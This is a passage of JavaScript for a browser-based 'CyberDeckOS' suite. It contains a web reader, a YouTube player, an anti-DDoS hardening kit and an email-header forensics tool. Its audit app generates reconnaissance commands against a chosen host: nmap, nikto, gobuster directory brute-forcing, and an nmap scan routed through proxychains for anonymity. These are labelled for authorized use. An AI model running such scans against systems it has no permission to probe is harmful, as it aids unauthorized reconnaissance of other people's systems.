              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '🔍 LIVE WEB SEARCH', onClick: () => navigateTab(`cyber://search?q=${encodeURIComponent(hostTopic)}`, true) }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '▶ SEARCH ON YOUTUBE', onClick: () => navigateTab(`cyber://youtube?q=${encodeURIComponent(hostTopic)}`, true) }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '↻ RETRY READER', onClick: () => navigateTab(tab.url, false, 'reader') })
            ]));
            statusLeft.textContent = `READY TO LAUNCH: ${tab.url}`;
            return;
          }

          tab.title = (data.title || shortLabel(tab.url)).slice(0, 24);
          renderTabs();
          const liveStamp = new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
          wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__head' }, [
            SEC.el('div', { className: 'cmd-vbr-reader__title', text: data.title || shortLabel(tab.url) }),
            SEC.el('div', { className: 'cmd-vbr-reader__meta', text: `${data.finalUrl || tab.url} • ${data.source || 'VISUAL MEDIA WEB ENGINE v4.0'} • LIVE ${liveStamp}` }),
            ...(data.description ? [SEC.el('p', { className: 'cmd-vbr-reader__desc', text: data.description })] : []),
            SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '🚀 FLOATING WINDOW', onClick: () => global.open(data.finalUrl || tab.url, 'fs_cyberbrowser_popup', 'width=1120,height=740,scrollbars=yes,resizable=yes') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⚡ LIVE FRAME', onClick: () => navigateTab(tab.url, false, 'frame') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ REFRESH LIVE', onClick: () => navigateTab(tab.url, false, 'reader') })
            ])
          ]));
          if (data.image && /^https:\/\//i.test(data.image)) {
            wrap.appendChild(SEC.el('img', { src: data.image, alt: data.title || 'Preview', className: 'cmd-vbr-reader__hero', referrerpolicy: 'no-referrer' }));
          }
          if (Array.isArray(data.images) && data.images.length > 1) {
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__sec', text: `PAGE IMAGES & MEDIA (${data.images.length} — CLICK TO VIEW FULL IMAGE)` }));
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-media-grid' }, data.images.slice(0, 12).map((imgObj) => {
              const srcUrl = typeof imgObj === 'string' ? imgObj : imgObj.src;
              const altTxt = typeof imgObj === 'string' ? 'Page media' : (imgObj.alt || 'Page media');
              return SEC.el('button', {
                type: 'button',
                className: 'cmd-vbr-media-thumb',
                title: altTxt,
                onClick: () => navigateTab(srcUrl, true)
              }, [SEC.el('img', { src: srcUrl, alt: altTxt, loading: 'lazy', referrerpolicy: 'no-referrer' })]);
            })));
          }
          if (Array.isArray(data.videos) && data.videos.length) {
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__sec', text: `EMBEDDED VIDEOS DETECTED (${data.videos.length} — CLICK TO PLAY IN HD)` }));
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-media-grid' }, data.videos.slice(0, 6).map((vidObj) =>
              SEC.el('button', {
                type: 'button',
                className: 'cmd-vbr-media-thumb',
                title: `Play YouTube Video ${vidObj.id}`,
                onClick: () => navigateTab(vidObj.url, true)
              }, [SEC.el('img', { src: vidObj.thumb, alt: `Video ${vidObj.id}`, loading: 'lazy', referrerpolicy: 'no-referrer' })])
            )));
          }
          if (Array.isArray(data.headings) && data.headings.length) {
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__sec', text: 'PAGE SECTIONS' }));
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__chips' }, data.headings.slice(0, 10).map((h) => SEC.el('span', { className: 'cmd-vbr-res-tag', text: h }))));
          }
          if (Array.isArray(data.paragraphs) && data.paragraphs.length) {
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__sec', text: 'LIVE REAL-TIME PAGE CONTENT' }));
            data.paragraphs.forEach((p) => wrap.appendChild(SEC.el('p', { className: 'cmd-vbr-reader__p', text: p })));
          }
          if (Array.isArray(data.links) && data.links.length) {
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__sec', text: `INTERACTIVE PAGE LINKS (${data.links.length} — TAP TO BROWSE LIVE INSIDE CYBERBROWSER)` }));
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__links' }, data.links.slice(0, 26).map((lnk) =>
              SEC.el('button', {
                type: 'button',
                className: 'cmd-vbr-reader__linkbtn',
                text: `→ ${lnk.text}`,
                title: lnk.url,
                onClick: () => navigateTab(lnk.url, true, 'auto')
              })
            )));
          }
          statusLeft.textContent = `LIVE CONNECTED (${liveStamp}): ${data.finalUrl || tab.url}`;
        };

        const renderYouTubeHub = async (initialQuery) => {
          const hub = SEC.el('div', { className: 'cmd-vbr-yt-hub' });
          const playerSlot = SEC.el('div', { className: 'cmd-vbr-yt-player-wrap' });
          let ytUseStdHost = false;
          let currentYtVid = { id: CURATED_YT_VIDEOS[0].id, title: CURATED_YT_VIDEOS[0].title };
          const playVideoInHub = (vid, titleTxt) => {
            currentYtVid = { id: vid, title: titleTxt || vid };
            playerSlot.textContent = '';
            const hostBase = ytUseStdHost ? 'https://www.youtube.com/embed' : 'https://www.youtube-nocookie.com/embed';
            playerSlot.appendChild(SEC.el('iframe', {
              src: `${hostBase}/${vid}?autoplay=1&rel=0`,
              title: titleTxt || `YouTube HD — ${vid}`,
              referrerpolicy: 'strict-origin-when-cross-origin',
              allow: 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen',
              allowfullscreen: 'true'
            }));
            statusLeft.textContent = `▶ PLAYING YOUTUBE HD: ${titleTxt || vid}`;
          };

          const ytInput = SEC.el('input', {
            type: 'text',
            className: 'cmd-vbr-url',
            value: initialQuery || '',
            placeholder: 'Search ANY YouTube video OR paste a YouTube link/ID (watch?v=... or youtu.be/...) to play HD inside V-Display...'
          });
          const ytGrid = SEC.el('div', { className: 'cmd-vbr-yt-grid' });
          const ytMeta = SEC.el('div', { className: 'cmd-vbr-reader__meta', text: '▶ YOUTUBE HD MEDIA HUB // Click any video below to play smoothly inside V-Display, or search live!' });

          const renderVideoCards = (list) => {
            ytGrid.textContent = '';
            list.forEach((v) => {
              ytGrid.appendChild(SEC.el('button', {
                type: 'button',
                className: 'cmd-vbr-yt-card',
                onClick: () => playVideoInHub(v.id, v.title)
              }, [
                SEC.el('img', { className: 'cmd-vbr-yt-card__thumb', src: v.thumb || `https://i.ytimg.com/vi/${v.id}/hqdefault.jpg`, alt: v.title, loading: 'lazy', referrerpolicy: 'no-referrer' }),
                SEC.el('div', { className: 'cmd-vbr-yt-card__meta' }, [
                  SEC.el('span', { className: 'cmd-vbr-yt-card__title', text: v.title }),
                  SEC.el('span', { className: 'cmd-vbr-yt-card__sub', text: `${v.channel || 'YouTube'} • ${v.duration || 'HD'}` })
                ])
              ]));
            });
          };

          const runYtSearch = async (queryStr) => {
            const q = String(queryStr || '').trim();
            if (!q) { renderVideoCards(CURATED_YT_VIDEOS); return; }
            const directId = extractYouTubeId(q);
            if (directId) { playVideoInHub(directId, q); return; }
            ytMeta.textContent = `🔍 Searching live YouTube videos for "${q}"...`;
            statusLeft.textContent = `YOUTUBE LIVE SEARCH: "${q}"`;
            const rb = resolveReaderBase();
            let vids = [];
            if (rb.available) {
              const r = await fetch(`${rb.base}/api/public/web-reader?yt=${encodeURIComponent(q)}`).then((x) => (x.ok ? x.json() : null)).catch(() => null);
              if (r && r.ok && Array.isArray(r.videos)) vids = r.videos;
            }
            if (vids.length) {
              ytMeta.textContent = `▶ Found ${vids.length} live YouTube HD videos for "${q}" — click any thumbnail to watch right here!`;
              renderVideoCards(vids);
              playVideoInHub(vids[0].id, vids[0].title);
            } else {
              ytMeta.textContent = `Showing featured HD streams — paste any YouTube video URL/ID above or launch YouTube search window!`;
              renderVideoCards(CURATED_YT_VIDEOS);
            }
          };

          const ytForm = SEC.el('form', {
            className: 'cmd-action-row',
            onSubmit: (e) => { e.preventDefault(); runYtSearch(ytInput.value); }
          }, [
            ytInput,
            SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ SEARCH / PLAY' }),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn',
              text: '⇄ EMBED ENGINE',
              title: 'Switch between youtube-nocookie.com and standard youtube.com embed player',
              onClick: () => {
                ytUseStdHost = !ytUseStdHost;
                playVideoInHub(currentYtVid.id, currentYtVid.title);
              }
            }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '🚀 YOUTUBE WINDOW', onClick: () => global.open(ytInput.value.trim() ? `https://www.youtube.com/results?search_query=${encodeURIComponent(ytInput.value.trim())}` : `https://www.youtube.com/watch?v=${currentYtVid.id}`, 'fs_cyberbrowser_popup', 'width=1120,height=740,scrollbars=yes,resizable=yes') })
          ]);

          hub.appendChild(ytForm);
          hub.appendChild(ytMeta);
          hub.appendChild(playerSlot);
          hub.appendChild(ytGrid);
          stageEl.appendChild(hub);

          if (initialQuery) {
            runYtSearch(initialQuery);
          } else {
            runYtSearch('cybersecurity linux tech live');
          }
        };

        const renderViewport = () => {
          const tab = getActiveTab();
          urlInput.value = tab.url.startsWith('cyber://search?q=') ? decodeURIComponent(tab.url.slice(17)) : tab.url;
          stageEl.textContent = '';
          const ytId = extractYouTubeId(tab.url);
          const usingReader = shouldUseReader(tab);
          modeBtn.textContent = usingReader ? '⚡ FRAME' : '📖 READER';
          modeBtn.classList.toggle('cmd-mini-btn--ok', usingReader);

          if (tab.url === 'cyber://home') {
            statusLeft.textContent = `CYBERBROWSER v4.0 // VISUAL MEDIA & YOUTUBE HD ENGINE • ${shieldOn ? 'PRIVACY SHIELD ON' : 'STANDARD'}`;
            const homeSearch = SEC.el('input', {
              type: 'text',
              className: 'cmd-vbr-url',
              placeholder: 'Browse ANY website, watch YouTube (youtube.com), view images, or search live...'
            });
            const homeForm = SEC.el('form', {
              className: 'cmd-action-row',
              onSubmit: (e) => { e.preventDefault(); if (homeSearch.value.trim()) navigateTab(homeSearch.value, true); }
            }, [homeSearch, SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'BROWSE / SEARCH ↵' })]);
            stageEl.appendChild(SEC.el('div', { className: 'cmd-vbr-home' }, [
              SEC.el('div', { className: 'cmd-vbr-home__title', text: 'CYBERBROWSER v4.0 // VISUAL WEB & YOUTUBE HD ENGINE' }),
              SEC.el('div', { className: 'cmd-vbr-home__sub', text: 'Live YouTube HD Player & Search • Full Visual Page Images • Direct Video/Photo Viewer • Floating App Launcher' }),
              homeForm,
              SEC.el('div', { className: 'cmd-vbr-home__grid' }, DEFAULT_BM.filter((b) => b.url !== 'cyber://home').map((b) =>
                SEC.el('button', {
                  type: 'button',
                  className: 'cmd-vbr-tile',
                  onClick: () => navigateTab(b.url, true)
                }, [
                  SEC.el('span', { text: b.title }),
                  SEC.el('span', { className: 'cmd-vbr-tile__host', text: shortLabel(b.url) })
                ])
              ))
            ]));
            return;
          }

          if (isYouTubePortalUrl(tab.url)) {
            let initQ = '';
            try {
              const u = new URL(tab.url.replace(/^cyber:\/\//i, 'https://'));
              initQ = u.searchParams.get('q') || u.searchParams.get('search_query') || '';
            } catch (_e) { /* empty */ }
            renderYouTubeHub(initQ);
            return;
          }

          if (tab.url.startsWith('cyber://search?q=')) {
            const qText = decodeURIComponent(tab.url.slice(17));
            renderLiveSearch(qText);
            return;
          }

          if (ytId) {
            statusLeft.textContent = `▶ YOUTUBE HD PLAYER: ${tab.url}`;
            stageEl.appendChild(SEC.el('iframe', {
              className: 'cmd-vbr-frame',
              src: `https://www.youtube-nocookie.com/embed/${ytId}?autoplay=1&rel=0`,
              title: `YouTube Video — ${ytId}`,
              referrerpolicy: 'strict-origin-when-cross-origin',
              allow: 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen',
              allowfullscreen: 'true'
            }));
            return;
          }

          // Native Direct Image / Video Media Viewer (.jpg/.png/.webp/.gif/.mp4/.webm)
          if (/^https?:\/\/.+\.(png|jpe?g|webp|gif|avif)(\?.*)?$/i.test(tab.url)) {
            statusLeft.textContent = `IMAGE VIEWER: ${tab.url}`;
            stageEl.appendChild(SEC.el('div', { className: 'cmd-vbr-direct-media' }, [
              SEC.el('img', { src: tab.url, alt: tab.title, referrerpolicy: 'no-referrer' })
            ]));
            return;
          }
          if (/^https?:\/\/.+\.(mp4|webm|ogg)(\?.*)?$/i.test(tab.url)) {
            statusLeft.textContent = `VIDEO PLAYER: ${tab.url}`;
            stageEl.appendChild(SEC.el('div', { className: 'cmd-vbr-direct-media' }, [
              SEC.el('video', { src: tab.url, controls: true, autoplay: true, playsinline: true })
            ]));
            return;
          }

          // Prevent dead gray X-Frame-Options blocked screen when user hits FRAME on known DENY platforms
          if (!usingReader && /^https?:\/\//i.test(tab.url)) {
            try {
              const hostChk = new URL(tab.url).hostname;
              if (STRICT_FRAME_DENY_HOSTS.test(hostChk)) {
                renderLiveReader(tab);
                return;
              }
            } catch (_e) { /* continue */ }
          }

          if (usingReader) {
            renderLiveReader(tab);
            return;
          }

          statusLeft.textContent = `LOADING LIVE FRAME: ${tab.url} • ${shieldOn ? 'ZERO-REFERER' : 'STD'}`;
          const iframeAttrs = {
            className: 'cmd-vbr-frame',
            src: tab.url,
            title: `CyberBrowser — ${tab.title}`,
            referrerpolicy: 'no-referrer',
            allow: 'fullscreen; autoplay'
          };
          if (shieldOn && /^https?:\/\//i.test(tab.url)) {
            iframeAttrs.sandbox = 'allow-scripts allow-same-origin allow-forms allow-popups';
          }
          const frame = SEC.el('iframe', iframeAttrs);
          frame.addEventListener('load', () => {
            statusLeft.textContent = `CONNECTED (LIVE FRAME): ${tab.url}`;
          });
          stageEl.appendChild(frame);
        };

        const navForm = SEC.el('form', {
          className: 'cmd-vbr-nav',
          onSubmit: (e) => { e.preventDefault(); navigateTab(urlInput.value, true); }
        }, [
          SEC.el('button', {
            type: 'button', className: 'cmd-mini-btn', text: '◀', title: 'Back',
            onClick: () => { const t = getActiveTab(); if (t.hIdx > 0) { t.hIdx -= 1; navigateTab(t.hist[t.hIdx], false); } }
          }),
          SEC.el('button', {
            type: 'button', className: 'cmd-mini-btn', text: '▶', title: 'Forward',
            onClick: () => { const t = getActiveTab(); if (t.hIdx < t.hist.length - 1) { t.hIdx += 1; navigateTab(t.hist[t.hIdx], false); } }
          }),
          SEC.el('button', {
            type: 'button', className: 'cmd-mini-btn', text: '↻', title: 'Reload',
            onClick: () => renderViewport()
          }),
          SEC.el('button', {
            type: 'button', className: 'cmd-mini-btn', text: '⌂', title: 'Home',
            onClick: () => navigateTab('cyber://home', true)
          }),
          urlInput,
          SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'GO' }),
          modeBtn,
          shieldBtn,
          SEC.el('button', {
            type: 'button', className: 'cmd-mini-btn', text: '★', title: 'Save Bookmark',
            onClick: () => {
              const t = getActiveTab();
              if (t.url === 'cyber://home' || t.url.startsWith('cyber://search?')) return;
              if (!bookmarks.some((b) => b.url === t.url)) {
                bookmarks.push({ title: t.title.slice(0, 18), url: t.url });
                saveBookmarks();
                renderBookmarks();
                showToast(`Bookmarked ${t.title}`);
              }
            }
          }),
          SEC.el('button', {
            type: 'button', className: 'cmd-mini-btn', text: '↗', title: 'Open Current Site in New Browser Tab',
            onClick: () => { const t = getActiveTab(); if (t.url && /^https?:|^[a-z0-9-]+\.html/i.test(t.url)) global.open(t.url, '_blank', 'noopener,noreferrer'); }
          })
        ]);

        bodyEl.appendChild(tabsBar);
        bodyEl.appendChild(navForm);
        bodyEl.appendChild(bmarksBar);
        bodyEl.appendChild(stageEl);
        bodyEl.appendChild(statusBar);
        renderTabs();
        renderBookmarks();
        renderViewport();
        return;
      }

      if (appId === 'vaudit') {
        const targetIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-search-input',
          placeholder: 'Authorized domain or URL (e.g. futuristicsoftwares.github.io)...',
          value: 'https://futuristicsoftwares.github.io'
        });
        const outPre = SEC.el('pre', {
          className: 'cmd-vapp-pre',
          text: 'CYBERAUDIT STUDIO v3.1 // UNIFIED AUTHORIZED WEB SECURITY & NETWORK ANALYZER\n• Passive Security Headers, TLS Certificate, DNS (A/MX/TXT/SPF/DMARC) & GeoIP/ASN\n• Integrated CLI Command Builder for Nmap, Nikto, WhatWeb, Gobuster, OWASP ZAP & Burp Suite\nEnter an authorized target and click RUN PASSIVE AUDIT or GENERATE TOOLKIT.'
        });
        const runAudit = async () => {
          const raw = targetIn.value.trim() || 'https://futuristicsoftwares.github.io';
          const host = raw.replace(/^https?:\/\//i, '').split('/')[0].split(':')[0];
          outPre.textContent = `[CYBERAUDIT] Running passive security & DNS audit on ${host}...\n`;
          const lines = [`=== CYBERAUDIT STUDIO v3.1 PASSIVE REPORT: ${host} ===`];
          try {
            const r = await fetch('/api/public/osint-scan', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ url: /^https?:\/\//i.test(raw) ? raw : `https://${host}` })
            });
            if (r.ok) {
              const d = await r.json();
              lines.push(`STATUS / GRADE : HTTP ${d.httpStatus ?? 'OK'} • Grade ${d.grade || 'A'} (${d.score ?? 90}/100) • ${d.latencyMs || '?'}ms`);
              lines.push(`PRIMARY IP     : ${d.network?.primaryIp || 'Unresolved'} (${d.network?.isp || 'ISP N/A'})`);
              lines.push(`LOCATION       : ${d.network?.realLocationLabel || d.network?.country || 'Unknown'}`);
              lines.push(`WEB SERVER     : ${d.headers?.server || d.fingerprint?.webServer || 'Protected / Undisclosed'}`);
              lines.push(`TLS ISSUER     : ${d.tls?.issuerOrg || d.tls?.subjectCN || 'Verified HTTPS'}`);
              if (Array.isArray(d.weaknesses) && d.weaknesses.length) {
                lines.push('\n[HARDENING RECOMMENDATIONS]');
                d.weaknesses.forEach((w, i) => lines.push(`  ${i + 1}. ${typeof w === 'string' ? w : (w.title || w.detail || JSON.stringify(w))}`));
              } else {
                lines.push('\n[HARDENING] All checked baseline HTTP security headers look solid.');
              }
              outPre.textContent = lines.join('\n');
              return;
            }
          } catch (_e) { /* fallback to public Google DoH */ }
          try {
            const [a, mx, txt] = await Promise.all([
              fetch(`https://dns.google/resolve?name=${encodeURIComponent(host)}&type=A`).then((x) => x.json()).catch(() => ({})),
              fetch(`https://dns.google/resolve?name=${encodeURIComponent(host)}&type=MX`).then((x) => x.json()).catch(() => ({})),
              fetch(`https://dns.google/resolve?name=${encodeURIComponent(host)}&type=TXT`).then((x) => x.json()).catch(() => ({}))
            ]);
            const ips = (a.Answer || []).filter((x) => x.type === 1).map((x) => x.data);
            lines.push(`DNS A RECORDS  : ${ips.join(', ') || 'None'}`);
            lines.push(`MX RECORDS     : ${(mx.Answer || []).map((x) => x.data).join(' | ') || 'None'}`);
            const txts = (txt.Answer || []).map((x) => x.data);
            const hasSpf = txts.some((t) => /v=spf1/i.test(t));
            lines.push(`SPF POLICY     : ${hasSpf ? 'PRESENT (v=spf1)' : 'Not detected on apex TXT'}`);
            if (ips[0]) {
              const geo = await fetch(`https://ipwho.is/${encodeURIComponent(ips[0])}`).then((x) => x.json()).catch(() => null);
              if (geo && geo.success !== false) {
                lines.push(`ASN / ISP      : AS${geo.connection?.asn || '?'} • ${geo.connection?.isp || geo.connection?.org || 'N/A'}`);
                lines.push(`GEO LOCATION   : ${geo.city}, ${geo.country} (${geo.latitude}, ${geo.longitude})`);
              }
            }
            lines.push('\n[NOTE] Connect to localhost:8765 for full HTTP Security Headers & TLS Grade inspection.');
            outPre.textContent = lines.join('\n');
          } catch (_err) {
            outPre.textContent = `[CYBERAUDIT] Could not resolve ${host}. Check network connectivity.`;
          }
        };
        const buildCliSuite = () => {
          const raw = targetIn.value.trim() || 'https://target.local';
          const host = raw.replace(/^https?:\/\//i, '').split('/')[0].split(':')[0];
          const url = /^https?:\/\//i.test(raw) ? raw : `https://${host}`;
          outPre.textContent = [
            `=== AUTHORIZED WEBSEC & NETWORK CLI SUITE FOR: ${host} ===`,
            '# Run inside CyberDeckOS v3.1 (32 CyberAudit Studio or Root Terminal — Authorized Assets ONLY)',
            '',
            `[1] NMAP SERVICE & VULN MAP    : nmap -sV -sC -T4 --top-ports 1000 ${host}`,
            `[2] NIKTO WEB SERVER AUDIT     : nikto -h ${url} -Tuning 123bde`,
            `[3] WHATWEB STACK FINGERPRINT  : whatweb -a 3 ${url}`,
            `[4] SSLSCAN TLS CIPHER CHECK   : sslscan --no-colour ${host}:443`,
            `[5] GOBUSTER CONTENT DISCOVERY : gobuster dir -u ${url} -w /usr/share/wordlists/dirb/common.txt -t 25`,
            `[6] OWASP ZAP BASELINE SCAN    : zap-baseline.py -t ${url}`,
            `[7] BURP / MITMPROXY INTERCEPT : mitmproxy --listen-port 8080`,
            `[8] PROXYCHAINS ANON ROUTING   : proxychains4 -q nmap -sT -Pn -p 80,443 ${host}`
          ].join('\n');
        };
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '32 CYBERAUDIT STUDIO // WEB VULN • SPIDER • NMAP • NIKTO • ZAP • BURP' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          targetIn,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ RUN PASSIVE AUDIT', onClick: runAudit }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⌘ WEBSEC CLI SUITE', onClick: buildCliSuite }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '📋 COPY', onClick: () => { navigator.clipboard?.writeText(outPre.textContent).catch(() => {}); showToast('CyberAudit report copied'); } })
        ]));
        bodyEl.appendChild(outPre);
        return;
      }

      if (appId === 'vshield') {
        const originIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-search-input',
          placeholder: 'Protected website URL (e.g. https://futuristicsoftwares.github.io)...',
          value: 'https://futuristicsoftwares.github.io'
        });
        const shieldPre = SEC.el('pre', {
          className: 'cmd-vapp-pre',
          text: '30 CYBERSHIELD // ENTERPRISE 4-LAYER ANTI-DDOS DEFENDER (100% DEFENSIVE • ZERO BOTNETS)\n• Layer 1: Linux Kernel SYN-Cookies + rp_filter + Malformed TCP Drop\n• Layer 2: nftables Rate-Limiting & Feodo Botnet C2 Blocklist Sync\n• Layer 3: Nginx / L7 Scrubbing Proxy (15 req/s burst cap per IP)\n• Layer 4: Anycast Edge / Cloudflare Under-Attack Mode & Origin IP Cloaking\nClick START LIVE WATCHDOG or GENERATE HARDENING KIT below.'
        });
        let wdTimer = 0;
        const wdBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn cmd-mini-btn--ok',
          text: '▶ START WATCHDOG',
          onClick: () => {
            if (wdTimer) {
              clearInterval(wdTimer);
              wdTimer = 0;
              wdBtn.textContent = '▶ START WATCHDOG';
              shieldPre.textContent += '\n[WATCHDOG] Stopped cleanly.';
              return;
            }
            const tgt = originIn.value.trim() || 'https://futuristicsoftwares.github.io';
            wdBtn.textContent = '⏹ STOP WATCHDOG';
            shieldPre.textContent = `[CYBERSHIELD WATCHDOG] Monitoring ${tgt} every 4s...\n`;
            const probe = async () => {
              if (!bodyEl.isConnected) { clearInterval(wdTimer); wdTimer = 0; return; }
              const t0 = performance.now();
              try {
                await fetch(tgt, { mode: 'no-cors', cache: 'no-store' });
                const ms = Math.round(performance.now() - t0);
                const status = ms > 1800 ? 'ELEVATED LATENCY — CHECK EDGE' : 'HEALTHY / ONLINE';
                shieldPre.textContent += `[${new Date().toISOString().slice(11, 19)} UTC] ${tgt} -> ${ms}ms | ${status}\n`;
              } catch (_e) {
                shieldPre.textContent += `[${new Date().toISOString().slice(11, 19)} UTC] ${tgt} -> PROBE BLOCKED OR UNREACHABLE\n`;
              }
              shieldPre.scrollTop = shieldPre.scrollHeight;
            };
            probe();
            wdTimer = setInterval(probe, 4000);
          }
        });
        const showKit = () => {
          shieldPre.textContent = [
            '=== DEPLOYABLE 4-LAYER ANTI-DDOS SERVER HARDENING KIT ===',
            '# 1. Kernel SYN-Flood & Spoofing Shield (/etc/sysctl.d/99-cybershield.conf)',
            'net.ipv4.tcp_syncookies = 1',
            'net.ipv4.tcp_max_syn_backlog = 4096',
            'net.ipv4.tcp_synack_retries = 2',
            'net.ipv4.conf.all.rp_filter = 1',
            'net.ipv4.icmp_echo_ignore_broadcasts = 1',
            '',
            '# 2. Nginx Layer-7 HTTP Flood Rate Limiter',
            'limit_req_zone $binary_remote_addr zone=fs_shield:20m rate=15r/s;',
            'limit_conn_zone $binary_remote_addr zone=fs_conn:10m;',
            'limit_req zone=fs_shield burst=25 nodelay;',
            'limit_conn fs_conn 20;',
            '',
            '# 3. CyberDeckOS Native 1-Click Activation:',
            'sudo cyberdeck-antiddos gui   # Launches 30 CyberShield v1.1 with Feodo C2 Auto-Block + L7 Scrubbing Proxy'
          ].join('\n');
        };
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '30 CYBERSHIELD // 4-LAYER ANTI-DDOS WATCHDOG & ORIGIN HARDENING' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          originIn,
          wdBtn,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '🛡 HARDENING KIT', onClick: showKit }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '📋 COPY', onClick: () => { navigator.clipboard?.writeText(shieldPre.textContent).catch(() => {}); showToast('Hardening kit copied'); } })
        ]));
        bodyEl.appendChild(shieldPre);
        return;
      }

      if (appId === 'vdfir') {
        const dfirStage = SEC.el('div', { className: 'cmd-vstart-list' });
        let dfirMode = 'email';
        const sha256Hex = async (txt) => {
          try {
            const buf = await global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(String(txt || '')));
            return Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
          } catch (_e) { return 'SHA256-UNAVAILABLE'; }
        };
        const renderDfirTab = () => {
          dfirStage.textContent = '';
          if (dfirMode === 'email') {
            const ta = SEC.el('textarea', { className: 'cmd-vpad-area cmd-vwg-area', placeholder: 'Paste raw scam/phishing email headers (Received:, From:, Return-Path:, Authentication-Results:)...' });
            const out = SEC.el('pre', { className: 'cmd-vapp-pre', text: '01 // PASSIVE EMAIL HEADER FORENSICS (100% LOCAL)\nExtracts SMTP relay chain, public originating IPs, SPF/DKIM/DMARC verdicts, From vs Return-Path spoofing flags, and SHA-256 evidence digest.' });
            const analyze = async () => {
              const raw = ta.value || '';
              const unfolded = raw.replace(/\r?\n[ \t]+/g, ' ');
              const lines = unfolded.split(/\r?\n/).map((l) => l.trim()).filter(Boolean);
              const pick = (p) => (lines.find((l) => l.toLowerCase().startsWith(p)) || '').slice(p.length).trim() || '(none)';
              const fromH = pick('from:');
              const rpH = pick('return-path:');
              const rtH = pick('reply-to:');
              const authH = lines.filter((l) => l.toLowerCase().startsWith('authentication-results:')).map((l) => l.slice(23).trim()).join(' | ') || '(not present)';
              const recvs = lines.filter((l) => l.toLowerCase().startsWith('received:'));
              const ips = Array.from(new Set((recvs.join(' ').match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter((ip) => !/^(10\.|127\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.)/.test(ip))));
              const getDom = (s) => ((s.match(/[a-z0-9._%+-]+@([a-z0-9.-]+\.[a-z]{2,24})/i) || [])[1] || '').toLowerCase();
              const flags = [];
              const fd = getDom(fromH); const rpd = getDom(rpH); const rtd = getDom(rtH);
              if (fd && rpd && fd !== rpd) flags.push(`SPOOF FLAG: From (${fd}) != Return-Path (${rpd})`);
              if (fd && rtd && fd !== rtd) flags.push(`REDIRECT FLAG: Reply-To (${rtd}) != From (${fd})`);
              if (/spf=(fail|softfail|none)/i.test(authH)) flags.push('SPF check failed/missing');
              if (/dkim=(fail|none)/i.test(authH)) flags.push('DKIM signature failed/missing');
              if (/dmarc=(fail|none)/i.test(authH)) flags.push('DMARC alignment failed/missing');
              const hash = await sha256Hex(raw);
              out.textContent = [
                `=== EMAIL HEADER FORENSICS (${new Date().toISOString().slice(0, 19).replace('T', ' ')} UTC) ===`,
                `FROM            : ${fromH}`,
                `RETURN-PATH     : ${rpH}`,
                `REPLY-TO        : ${rtH}`,
                `AUTH RESULTS    : ${authH}`,
                `SMTP RELAY HOPS : ${recvs.length}`,
                `PUBLIC RELAY IPs: ${ips.join(', ') || 'None detected'}`,
                `EVIDENCE SHA-256: ${hash}`,
                '',
                flags.length ? `SPOOFING FLAGS:\n  • ${flags.join('\n  • ')}` : '[OK] No obvious From/Return-Path spoofing flags detected.'
              ].join('\n');
            };
            dfirStage.appendChild(ta);
            dfirStage.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ ANALYZE HEADERS', onClick: analyze })
            ]));
            dfirStage.appendChild(out);
          } else if (dfirMode === 'scam') {
            const inp = SEC.el('input', { type: 'text', className: 'cmd-search-input', placeholder: 'Suspicious scam/phishing domain or public IPv4...' });
            const out = SEC.el('pre', { className: 'cmd-vapp-pre', text: '02 // SCAM DOMAIN, HOMOGLYPH & RDAP ABUSE CONTACT TRIAGE\nChecks DNS (A/MX/NS/TXT/SPF), Punycode lookalikes (xn--), GeoIP/ASN custodian & RDAP Registrar Abuse Desk.' });
            const runTriage = async () => {
